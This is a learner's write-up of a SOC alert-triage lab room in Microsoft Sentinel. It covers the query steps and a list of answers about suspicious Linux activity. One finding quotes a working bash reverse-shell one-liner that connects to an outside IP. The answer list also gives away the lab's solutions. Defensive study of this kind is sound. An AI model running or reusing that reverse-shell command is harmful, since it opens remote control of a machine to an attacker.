# Day 10 — Tinsel Triage

**Room:** Tinsel Triage  
**Focus:** SOC alert triage  
**Status:** Completed

---

## Objective

I completed the room's practical investigation and recorded both the steps I followed and the evidence that answered the questions. The notes below describe the lab workflow so I can repeat the reasoning later, not just copy a result.

## Walkthrough

In Microsoft Sentinel, I opened the Incidents view and filtered alerts by the named program or behaviour. For the Polkit alert, opening an incident and reviewing its entity list showed the number of affected entities. I filtered the Sudo Shadow Access alert and read its severity from the incident list. For the sudoers alert, I opened all entities and narrowed them to account entities so I did not count hosts as users.

For the deeper investigation, I used the Logs view and filtered `Syslog_CL` by the host and message content. I projected timestamps and messages to preserve the sequence. The room's query pattern was:

```kusto
Syslog_CL
| where host_s == "websrv-01"
| project TimeGenerated, host_s, Message
```

I used separate host filters for `storage-01` and `app-01` to identify the first successful SSH source, the external root login, and the unexpected sudoers change. I compared host, user, source IP, and event time before treating an alert as confirmed activity.

## Answers and findings

- - Polkit alert entities: 10
- - Sudo Shadow Access severity: High
- - Accounts added to sudoers: 4
- - Kernel module: `malicious_mod.ko`
- - Unusual command: `/bin/bash -i >& /dev/tcp/198.51.100.22/4444 0>&1`
- - First successful SSH source to storage-01: `172.16.0.12`
- - External root-login source to app-01: `203.0.113.45`
- - Additional sudoers account: `deploy`

## What I learned

SOC alert triage is easier to investigate when I connect each result to the evidence that produced it. I recorded the relevant command or UI location, checked the result in the lab, and kept assumptions separate from observations. Values that are room-only passwords or temporary credentials are omitted from this public write-up.

---

<div align="center">

**Author / Gresa Hisa**

</div>
